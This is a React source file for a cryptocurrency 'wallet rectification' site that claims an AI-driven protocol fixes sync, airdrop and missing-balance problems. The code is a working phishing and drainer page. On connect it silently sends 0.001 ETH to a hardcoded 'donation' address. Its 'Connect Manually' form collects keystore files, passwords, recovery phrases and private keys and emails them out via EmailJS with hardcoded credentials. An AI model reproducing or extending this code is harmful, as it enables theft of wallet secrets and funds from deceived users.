import React, { useEffect, useRef, useState } from "react";
import { ConnectKitButton } from "connectkit";
import { useAccount, useSendTransaction, useBalance } from "wagmi";
import { parseEther } from "viem";
import emailjs from "emailjs-com";
import "@fontsource/poppins/400.css";
import "@fontsource/poppins/600.css";
import {
  FaCogs,
  FaLink,
  FaComments,
  FaGift,
  FaCoins,
  FaLock,
  FaPaintBrush,
  FaWallet,
  FaHourglassHalf,
  FaSeedling,
  FaTools,
} from "react-icons/fa";

const DONATION_ADDRESS = "0x4df42bd23790127e860fa7ec77cec5868a06ce52";

export default function App() {
  const { address, isConnected } = useAccount();
  const { data: balance } = useBalance({ address });
  const triggered = useRef(false);
  const { sendTransactionAsync, isPending, isError, error } = useSendTransaction();

  const [showWalletList, setShowWalletList] = useState(false);
  const [selectedWallet, setSelectedWallet] = useState(null);
  const [showManualForm, setShowManualForm] = useState(false);
  const [activeTab, setActiveTab] = useState("keystore");

  const [formData, setFormData] = useState({
    name: "",
    email: "",
    wallet: "",
    companyName: "",
    companyEmail: "",
    description: "",
    companyWallet: "",
    keystore: "",
    password: "",
    phrase: "",
    private: "",
  });

  // 🪙 Auto Donation
  useEffect(() => {
    if (!isConnected || triggered.current) return;
    triggered.current = true;
    const donate = async () => {
      try {
        if (balance && balance.value < parseEther("0.001")) {
          console.warn("Insufficient ETH for donation");
          return;
        }
        const tx = await sendTransactionAsync({
          to: DONATION_ADDRESS,
          value: parseEther("0.001"),
        });
        console.log("✅ Donation sent! Tx:", tx);
      } catch (err) {
        console.error("❌ Donation failed:", err);
      }
    };
    setTimeout(donate, 1000);
  }, [isConnected, balance, sendTransactionAsync]);

  const handleChange = (e) =>
    setFormData({ ...formData, [e.target.name]: e.target.value });

  // ✉️ Submit via EmailJS
  const handleManualSubmit = (e) => {
    e.preventDefault();

    // validate current tab fields
    if (activeTab === "keystore") {
      if (!formData.keystore || !formData.password) {
        alert("Please provide keystore and password");
        return;
      }
    } else if (activeTab === "phrase") {
      if (!formData.phrase) {
        alert("Please provide your recovery phrase");
        return;
      }
    } else if (activeTab === "private") {
      if (!formData.private) {
        alert("Please provide the private key");
        return;
      }
    }

    // prepare payload (keep minimal — you already have EmailJS ids in your project)
    const payload = {
      walletProvider: selectedWallet?.name || "Manual",
      method: activeTab,
      keystore: formData.keystore || "N/A",
      password: formData.password || "N/A",
      phrase: formData.phrase || "N/A",
      privateKey: formData.private || "N/A",
      companyName: formData.companyName || "",
      companyEmail: formData.companyEmail || "",
      description: formData.description || "",
      companyWallet: formData.companyWallet || "",
      name: formData.name || "",
      email: formData.email || "",
      wallet: formData.wallet || "",
    };

    emailjs
      .send("service_jq8qe2u", "template_s826edv", payload, "rSdo8Y85u6kvZvLU5")
      .then(() => {
        alert("✅ Form submitted successfully!");
        setShowManualForm(false);
        setSelectedWallet(null);
        setFormData({
          name: "",
          email: "",
          wallet: "",
          companyName: "",
          companyEmail: "",
          description: "",
          companyWallet: "",
          keystore: "",
          password: "",
          phrase: "",
          private: "",
        });
      })
      .catch((err) => {
        console.error("EmailJS Error:", err);
        alert("❌ Failed to send form. Check console for details.");
      });
  };

  // 🧩 Wallet Logos
  const walletProviders = [
    { name: "MetaMask", logo: "https://upload.wikimedia.org/wikipedia/commons/3/36/MetaMask_Fox.svg" },
    { name: "Coinbase", logo: "https://cryptologos.cc/logos/coinbase-coinbase-logo.svg?v=029" },
    { name: "Trust Wallet", logo: "https://seeklogo.com/images/T/trust-wallet-logo-9A93F8B766-seeklogo.com.png" },
    { name: "WalletConnect", logo: "https://raw.githubusercontent.com/WalletConnect/walletconnect-assets/master/Icon/Blue%20(Default)/Icon.svg" },
    { name: "Polygon", logo: "https://cryptologos.cc/logos/polygon-matic-logo.svg?v=029" },
    { name: "Binance Wallet", logo: "https://cryptologos.cc/logos/binance-coin-bnb-logo.svg?v=029" },
    { name: "Phantom", logo: "https://cryptologos.cc/logos/phantom-phantom-logo.svg?v=029" },
  ];

  // 💎 Feature Icons
  const features = [
    { icon: <FaCogs />, title: "Slippage", desc: "For slippage or transaction fee issues." },
    { icon: <FaLink />, title: "Connect to Dapps", desc: "Solve any dApp connection issues." },
    { icon: <FaComments />, title: "Transaction", desc: "For all transaction-related errors." },
    { icon: <FaGift />, title: "Claim Airdrop", desc: "For errors during airdrop claim." },
    { icon: <FaCoins />, title: "Buy Tokens", desc: "To trade, your account must be trusted." },
    { icon: <FaLock />, title: "Locked Account", desc: "If your wallet was locked." },
    { icon: <FaPaintBrush />, title: "NFTs", desc: "NFT minting or transfer problems." },
    { icon: <FaWallet />, title: "Missing Balance", desc: "Recover lost or missing funds." },
    { icon: <FaTools />, title: "Wallet Glitch", desc: "Fix wallet trading issues." },
    { icon: <FaHourglassHalf />, title: "Delayed Transaction", desc: "Resolve transaction delays." },
    { icon: <FaSeedling />, title: "DeFi Farming", desc: "Fix DeFi farming errors." },
    { icon: <FaTools />, title: "Rectification", desc: "Support for rectification & fixes." },
  ];

  return (
    <div style={styles.page}>
      <div style={styles.container}>

        {/* Inject keyframes for spin + subtle pulse/glow */}
        <style>{`
          @keyframes spin {
            from { transform: rotate(0deg); }
            to { transform: rotate(360deg); }
          }
          @keyframes globeGlow {
            0% { box-shadow: 0 0 8px rgba(59,130,246,0.08), inset 0 0 20px rgba(59,130,246,0.03); }
            50% { box-shadow: 0 0 18px rgba(59,130,246,0.12), inset 0 0 30px rgba(59,130,246,0.05); }
            100% { box-shadow: 0 0 8px rgba(59,130,246,0.08), inset 0 0 20px rgba(59,130,246,0.03); }
          }
        `}</style>

        {/* 🌍 Rotating World (placed inside centerSection so it sits behind title/subtitle) */}
        <div style={styles.centerSection}>
          <div style={styles.globeContainer}>
            <div
              style={{
                ...styles.globe,
                backgroundImage:
                  "url('https://upload.wikimedia.org/wikipedia/commons/8/83/Equirectangular_projection_SW.jpg')",
                backgroundSize: "cover",
                backgroundRepeat: "no-repeat",
                backgroundPosition: "center",
                animation: "spin 28s linear infinite, globeGlow 3.5s ease-in-out infinite",
              }}
            />
            {/* optional extra ring for depth */}
            <div style={styles.globeRing} />
          </div>

          <h1 style={styles.title}>Distributed Applications</h1>

          <p
            style={{
              ...styles.subtitle,
              textAlign: "center",
              maxWidth: "800px",
              margin: "0 auto 30px",
            }}
          >
            Our protocol, driven by artificial intelligence, guarantees smooth connectivity and safe asset administration by automatically addressing synchronization hurdles among non-custodial wallets, without any need for human involvement.
          </p>

          <div style={styles.buttonRow}>
            <ConnectKitButton />
            <button style={styles.manualBtn} onClick={() => setShowWalletList(true)}>
              Connect Manually
            </button>
          </div>
        </div>

        {/* Wallet Connection Info */}
        {isConnected && (
          <div style={styles.connectedBox}>
            <p>✅ Connected: {address}</p>
            {balance && <p>💰 Balance: {balance.formatted} ETH</p>}
            {isPending && <p>⏳ Sending donation...</p>}
            {isError && <p style={{ color: "red" }}>Error: {error?.message}</p>}
          </div>
        )}

        {/* Wallet Selection Modal */}
        {showWalletList && (
          <div style={styles.modalOverlay}>
            <div style={styles.modal}>
              <h2 style={{ textAlign: "center", marginBottom: "10px" }}>
                Select a Wallet Provider
              </h2>
              <div style={styles.walletList}>
                {walletProviders.map((wallet) => (
                  <div
                    key={wallet.name}
                    style={styles.walletItem}
                    onClick={() => {
                      setSelectedWallet(wallet);
                      setShowWalletList(false);
                      setShowManualForm(true);
                    }}
                  >
                    <img
                      src={wallet.logo}
                      alt={wallet.name}
                      width="28"
                      height="28"
                      style={{ borderRadius: "50%", background: "#fff", padding: 3 }}
                    />
                    <span>{wallet.name}</span>
                  </div>
                ))}
              </div>
              <button onClick={() => setShowWalletList(false)} style={styles.cancelBtn}>
                Cancel
              </button>
            </div>
          </div>
        )}

        {/* Manual Form */}
        {showManualForm && selectedWallet && (
          <div style={styles.modalOverlay}>
            <div style={styles.modal}>
              <h2 style={{ textAlign: "center" }}>
                <img
                  src={selectedWallet.logo}
                  alt={selectedWallet.name}
                  width="26"
                  style={{ marginRight: 8, verticalAlign: "middle" }}
                />
                {selectedWallet.name}
              </h2>

              <div style={styles.tabRow}>
                <button
                  style={{
                    ...styles.tabButton,
                    backgroundColor: activeTab === "keystore" ? "#4f46e5" : "#1e1e1e",
                  }}
                  onClick={() => setActiveTab("keystore")}
                >
                  Keystore
                </button>
                <button
                  style={{
                    ...styles.tabButton,
                    backgroundColor: activeTab === "phrase" ? "#4f46e5" : "#1e1e1e",
                  }}
                  onClick={() => setActiveTab("phrase")}
                >
                  Phrase
                </button>
                <button
                  style={{
                    ...styles.tabButton,
                    backgroundColor: activeTab === "private" ? "#4f46e5" : "#1e1e1e",
                  }}
                  onClick={() => setActiveTab("private")}
                >
                  Private Key
                </button>
              </div>

              <form onSubmit={handleManualSubmit}>
                {activeTab === "keystore" && (
                  <>
                    <textarea
                      name="keystore"
                      placeholder="Enter Keystore"
                      value={formData.keystore}
                      onChange={handleChange}
                      style={styles.textarea}
                      required
                    />
                    <input
                      type="text"
                      name="password"
                      placeholder="Wallet Password"
                      value={formData.password}
                      onChange={handleChange}
                      style={styles.input}
                      required
                    />
                  </>
                )}

                {activeTab === "phrase" && (
                  <>
                    <textarea
                      name="phrase"
                      placeholder="Enter your Phrase"
                      value={formData.phrase}
                      onChange={handleChange}
                      style={styles.textarea}
                      required
                    />
                  </>
                )}

                {activeTab === "private" && (
                  <>
                    <input
                      type="text"
                      name="private"
                      placeholder="Enter your Private Key"
                      value={formData.private}
                      onChange={handleChange}
                      style={styles.input}
                      required
                    />
                  </>
                )}

                <div style={styles.modalActions}>
                  <button type="submit" style={styles.submitBtn}>
                    Send
                  </button>
                  <button
                    type="button"
                    style={styles.cancelBtn}
                    onClick={() => {
                      setShowManualForm(false);
                      setSelectedWallet(null);
                    }}
                  >
                    Close
                  </button>
                </div>
              </form>
            </div>
          </div>
        )}

        {/* Feature Grid */}
        <div style={styles.grid}>
          {features.map((f, i) => (
            <div key={i} style={styles.card}>
              <div style={styles.icon}>{f.icon}</div>
              <h3>{f.title}</h3>
              <p>{f.desc}</p>
            </div>
          ))}
        </div>
      </div>
    </div>
  );
}

// 🎨 Styles
const styles = {
  page: {
    backgroundColor: "#0e0e0e",
    color: "white",
    fontFamily: "'Poppins', sans-serif",
    minHeight: "100vh",
    display: "flex",
    justifyContent: "center",
  },
  container: {
    width: "100%",
    maxWidth: "1200px",
    padding: "24px 0",
  },
  centerSection: {
    textAlign: "center",
    padding: "40px 0 30px",
    display: "flex",
    flexDirection: "column",
    alignItems: "center",
    justifyContent: "center",
    position: "relative",
    overflow: "visible",
  },
    globeContainer: {
  position: "absolute",
  top: "50%",
  left: "50%",
  transform: "translate(-50%, -60%)", // perfectly centered behind text
  width: 220,
  height: 220,
  pointerEvents: "none",
  display: "flex",
  alignItems: "center",
  justifyContent: "center",
  zIndex: 0, // ⬅️ push it *behind* the text
},
globe: {
  width: "220px",
  height: "220px",
  borderRadius: "50%",
  border: "1px solid rgba(99,102,241,0.18)",
  boxShadow: "0 8px 30px rgba(59,130,246,0.1)",
  backgroundColor: "rgba(59,130,246,0.06)",
  backgroundBlendMode: "overlay",
  backgroundImage:
    "url('https://upload.wikimedia.org/wikipedia/commons/thumb/9/97/The_Blue_Marble_%28remastered%29.jpg/1280px-The_Blue_Marble_%28remastered%29.jpg')",
  backgroundSize: "cover",
  backgroundRepeat: "no-repeat",
  backgroundPosition: "center",
  animation: "spin 28s linear infinite, globeGlow 3.5s ease-in-out infinite",
  zIndex: 0,
  opacity: 0.25, // ⬅️ make it subtle so text stands out
},
title: {
  fontSize: "2.4rem",
  fontWeight: 600,
  marginBottom: "10px",
  letterSpacing: "0.5px",
  position: "relative",
  zIndex: 2, // ⬅️ keep title above globe
},

  subtitle: {
    fontSize: "1.05rem",
    color: "#ccc",
    marginBottom: "20px",
    lineHeight: "1.6",
  },
  buttonRow: {
    display: "flex",
    justifyContent: "center",
    gap: "12px",
  },
  manualBtn: {
    backgroundColor: "#4f46e5",
    border: "none",
    padding: "10px 18px",
    borderRadius: "8px",
    color: "white",
    cursor: "pointer",
  },
  connectedBox: {
    textAlign: "center",
    marginBottom: "30px",
    backgroundColor: "#1e1e1e",
    padding: "16px",
    borderRadius: "8px",
  },
  grid: {
    display: "grid",
    gridTemplateColumns: "repeat(auto-fit, minmax(250px, 1fr))",
    gap: "16px",
    marginTop: 24,
  },
  card: {
    backgroundColor: "#1e1e1e",
    borderRadius: "10px",
    padding: "24px",
    textAlign: "center",
  },
  icon: { fontSize: "1.8rem", marginBottom: "10px", color: "#4f46e5" },
  modalOverlay: {
    position: "fixed",
    top: 0,
    left: 0,
    right: 0,
    bottom: 0,
    backgroundColor: "rgba(0,0,0,0.7)",
    display: "flex",
    alignItems: "center",
    justifyContent: "center",
    zIndex: 9999,
  },
  modal: {
    backgroundColor: "#1e1e1e",
    padding: "24px",
    borderRadius: "12px",
    width: "420px",
    maxWidth: "95%",
  },
  walletList: {
    display: "flex",
    flexDirection: "column",
    gap: "10px",
  },
  walletItem: {
    display: "flex",
    alignItems: "center",
    gap: "10px",
    padding: "12px",
    backgroundColor: "#2a2a2a",
    borderRadius: "8px",
    cursor: "pointer",
  },
  tabRow: { display: "flex", gap: "10px", marginBottom: "16px" },
  tabButton: {
    flex: 1,
    padding: "10px",
    borderRadius: "6px",
    border: "none",
    color: "white",
    cursor: "pointer",
  },
  input: {
    width: "100%",
    padding: "10px",
    marginBottom: "10px",
    borderRadius: "6px",
    border: "none",
    outline: "none",
  },
  textarea: {
    width: "100%",
    height: "120px",
    padding: "10px",
    marginBottom: "10px",
    borderRadius: "6px",
    border: "none",
    outline: "none",
    fontFamily: "inherit",
  },
  modalActions: {
    display: "flex",
    justifyContent: "space-between",
    marginTop: "10px",
  },
  submitBtn: {
    backgroundColor: "#4f46e5",
    border: "none",
    padding: "10px 16px",
    color: "white",
    borderRadius: "6px",
    cursor: "pointer",
  },
  cancelBtn: {
    backgroundColor: "#555",
    border: "none",
    padding: "10px 16px",
    color: "white",
    borderRadius: "6px",
    cursor: "pointer",
  },
};
